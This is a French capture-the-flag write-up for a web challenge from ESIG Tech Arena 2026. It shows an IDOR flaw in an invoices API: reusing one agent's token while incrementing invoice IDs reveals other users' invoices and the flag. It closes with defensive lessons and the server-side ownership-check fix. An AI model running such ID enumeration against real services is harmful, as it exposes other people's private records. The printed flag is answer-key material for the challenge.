---
title: "ESIG Tech Arena CTF 2026 : web-idor"
description: "Énumération de factures sans vérification de propriété."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | ESIG Tech Arena CTF 2026 |
| **Catégorie** | Web |
| **Équipe** | Chibrax2000 |
| **Points** | 100 |
| **Cible** | `https://chal-20-web-idor.ctf.esig.tg` |
| **Flag** | `ESIGctf{1d0r_f4ctur3s_d1r3ct10n}` |
| **Résolu par** | **Dooom** |

---

---

## 1. Reconnaissance

La page d'accueil fournit directement le contexte de session :

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_5.png)
{: .shadow .rounded-10 }

```

Connecté en tant que agent_dupont.
Votre token : T0k3n_Ag3nt_Dup0nt_2026
Vos factures : /api/invoices/1?token=...
```

Le token est visiblement lié au nom de l'agent (`T0k3n_Ag3nt_Dup0nt_2026`), ce qui suggère déjà une logique d'autorisation faible probablement pas de vérification côté serveur que l'`id` de la ressource demandée appartient bien au titulaire du token.

## 2. Test de la ressource légitime

Requête sur la facture indiquée par défaut :

```
GET /api/invoices/1?token=T0k3n_Ag3nt_Dup0nt_2026
```

**Réponse :**

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_6.png)
{: .shadow .rounded-10 }

```json
{
  "id": 1,
  "amount": "150 EUR",
  "note": "Frais de mission Lyon",
  "owner": "agent_dupont"
}
```

Confirme que l'`id=1` correspond bien à une facture d'`agent_dupont`, propriétaire légitime du token utilisé.

## 3. Exploitation de l'IDOR

L'API n'effectue aucun contrôle d'accès vérifiant que le `token` fourni correspond bien au `owner` de la ressource demandée par `id`. Il suffit d'incrémenter l'identifiant dans l'URL, en conservant le même token :

```
GET /api/invoices/2?token=T0k3n_Ag3nt_Dup0nt_2026
```

**Réponse :**

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_7.png)
{: .shadow .rounded-10 }

```json
{
  "id": 2,
  "amount": "89 EUR",
  "note": "Materiel photo",
  "owner": "agent_martin"
}
```

-> Accès à une facture appartenant à un **autre agent** (`agent_martin`) avec le token d'`agent_dupont`. Confirmation de la vulnérabilité IDOR (Insecure Direct Object Reference) : le contrôle d'accès repose uniquement sur la connaissance de l'`id`, pas sur une vérification de propriété.

En continuant l'énumération :

```
GET /api/invoices/3?token=T0k3n_Ag3nt_Dup0nt_2026
```

**Réponse :**

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_8.png)
{: .shadow .rounded-10 }

```json
{
  "id": 3,
  "amount": "12000 EUR",
  "note": "Dossier CLASSIFIE - Operation Mer Noire. Flag: ESIGctf{1d0r_f4ctur3s_d1r3ct10n}",
  "owner": "direction"
}
```

-> Facture appartenant au compte `direction`, contenant le flag.

## 4. Points clés à retenir

- **IDOR = absence de contrôle d'autorisation par ressource** : l'authentification (token valide) ne garantit pas l'autorisation (droit d'accéder à CETTE ressource précise).
- Un identifiant **séquentiel et prévisible** (`1`, `2`, `3`) facilite grandement l'énumération un identifiant opaque (UUID) ne corrige pas le problème de fond mais ralentit l'attaque.
- Le correctif côté serveur doit vérifier, à chaque requête : `invoice.owner == token.owner`, indépendamment de la valeur d'`id` demandée.
- Toujours tester la manipulation d'identifiants numériques dans les URLs/API dès qu'un token ou une session est présente c'est une des vulnérabilités web les plus fréquentes et rapides à vérifier.

## 5. Flag

```
ESIGctf{1d0r_f4ctur3s_d1r3ct10n}
```

---

*Challenge résolu par **Dooom***
